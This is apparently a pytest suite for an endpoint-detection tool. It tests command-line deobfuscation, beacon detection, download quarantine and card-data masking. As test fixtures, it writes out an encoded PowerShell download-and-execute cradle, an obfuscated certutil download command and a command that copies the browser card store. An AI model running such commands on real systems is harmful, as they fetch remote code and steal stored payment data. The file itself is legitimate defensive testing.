import os
import sys
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from endpointdefense import ALERT, beacon, cmdline, datascan, downloads, evaluate, evasion, hardening, trace
from endpointdefense.core import is_external
from endpointdefense.fixtures import C, P, b64
from endpointdefense.rules import _dist1, analyze_snapshot


def top(procs, conns=(), autoruns=()):
    fs = analyze_snapshot({"processes": procs, "connections": list(conns), "autoruns": list(autoruns)})
    return fs[0] if fs else None


def test_eval_thresholds_hold():
    m = evaluate.metrics(evaluate.run())
    assert m["precision"] == 1.0 and m["recall"] >= 0.9


def test_redteam_variants_all_detected():
    assert not [r["id"] for r in evasion.run() if r["evaded"]]
    assert not [r["id"] for r in evasion.run(evasion.unseen()) if r["evaded"]]


def test_is_external_handles_doc_ranges_and_mapped_ipv6():
    assert is_external("198.51.100.9") and is_external("::ffff:198.51.100.9")
    assert not is_external("192.168.1.5") and not is_external("::ffff:10.0.0.1") and not is_external("127.0.0.1")


def test_normalize_undoes_caret_quotes_and_dashes():
    assert cmdline.normalize('c^e^r^t""util \u2013urlcache') == "certutil -urlcache"


def test_encoded_powershell_is_decoded():
    enc = b64("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')")
    hit = cmdline.analyze(f"powershell -w hidden -enc {enc}")[0]
    assert hit.score >= 85 and "decodes to" in hit.evidence


def test_transposition_lookalike():
    assert _dist1("scvhost", "svchost") and not _dist1("chrome", "svchost")


def test_benign_admin_commands_stay_quiet():
    for cmd in ("certutil -hashfile a.iso SHA256", "schtasks /query", "net user", "wmic cpu get name", "vssadmin list shadows"):
        f = top([P(cmd.split()[0] + ".exe", cmd)])
        assert f is None or f.score < ALERT, cmd


def test_browser_card_store_theft_detected():
    f = top([P("cmd.exe", 'cmd /c copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Web Data" C:\\Users\\Public\\w.db')])
    assert f.rule == "R20-browser-store" and f.score >= ALERT


def test_renamed_remote_tool_detected_by_original_name():
    f = top([P("chrome_update.exe", path="C:\\Users\\u\\Downloads\\chrome_update.exe", sig="NotSigned", orig="AnyDesk.exe")])
    assert f.score >= ALERT


def test_datascan_masks_and_validates_cards():
    hits = datascan.scan_text("visa card 4111 1111 1111 1111 exp 12/29, order 1234567812345678")
    cards = [h for h in hits if h["type"] == "card"]
    assert len(cards) == 1 and cards[0]["masked"] == "Visa ending 1111" and cards[0]["confidence"] == "likely"
    assert "4111 1111" not in str(hits)
    assert not datascan.luhn("4111111111111112")
    # real-run regressions: decimals, hashes and code variables are not secrets
    assert not datascan.scan_text('{"x": 0.4111111111111111, "hash": "a4111111111111111f"}', ".json")
    assert not datascan.scan_text("password = None\nself.password = password_input", ".py")
    assert datascan.scan_text('password = "hunter2024"', ".py")
    assert datascan.scan_text("db_password=S3cr3tValue", ".env")


def test_downloads_guard_scores_tricks(tmp_path):
    (tmp_path / "invoice.pdf.exe").write_bytes(b"MZ" + b"\0" * 64)
    (tmp_path / "photo.jpg").write_bytes(b"MZ" + b"\0" * 64)  # executable disguised as an image
    (tmp_path / "notes.txt").write_text("hello")
    with zipfile.ZipFile(tmp_path / "docs.zip", "w") as z:
        z.writestr("scan.js", "x")
    res = {r["name"]: r for r in downloads.scan(str(tmp_path))}
    assert res["invoice.pdf.exe"]["score"] >= 80
    assert res["photo.jpg"]["score"] >= 70
    assert res["docs.zip"]["score"] >= 45
    assert "notes.txt" not in res


def test_quarantine_is_reversible(tmp_path):
    f = tmp_path / "dl"; f.mkdir()
    bad = f / "setup.scr"; bad.write_bytes(b"MZ")
    q = tmp_path / "q"
    moved = downloads.quarantine(downloads.scan(str(f)), str(q), min_score=60)
    assert moved and not bad.exists()
    assert downloads.restore(str(q), str(bad)) and bad.exists()


def test_beacon_detects_steady_checkins():
    samples = [{"t": i * 10000, "pid": 7, "raddr": "198.51.100.9", "rport": 443, "lport": 50000 + i} for i in range(6)]
    samples += [{"t": t, "pid": 8, "raddr": "198.51.100.10", "rport": 443, "lport": 60000 + k} for k, t in enumerate((0, 1000, 30000, 31000, 90000))]
    fs = beacon.analyze(samples, {"7": "rat", "8": "browser"})
    assert any(f.rule == "R26-beacon" and f.pid == 7 for f in fs)
    assert not any(f.rule == "R26-beacon" and f.pid == 8 for f in fs)


def test_trace_walks_lineage_and_persistence():
    w = P("WINWORD.EXE", path="C:\\Program Files\\Office\\WINWORD.EXE")
    k = P("powershell.exe", "powershell -enc AAAA", ppid=w["pid"])
    snap = {"processes": [w, k], "connections": [C(k["pid"], "198.51.100.9", 443)],
            "autoruns": [{"kind": "RunKey", "name": "x", "command": "powershell.exe -w hidden"}]}
    t = trace.trace(snap, k["pid"])
    assert [p["name"] for p in t["lineage"]] == ["powershell.exe", "WINWORD.EXE"]
    assert t["external_peers"] == ["198.51.100.9:443"] and t["persistence"]


def test_hardening_never_emits_live_commands():
    res = hardening.checks({"defender": {"rt": False, "behavior": True, "tamper": False, "sigage": 9}, "rdp_deny": 0, "hide_ext": 1})
    text = hardening.script(res)
    lines = [l for l in text.splitlines() if l.strip()]
    assert lines and all(l.startswith("#") for l in lines)
    assert "AuditMode" in text and "d4f940ab-401b-4efc-aadc-ad5f3c50688a" in text
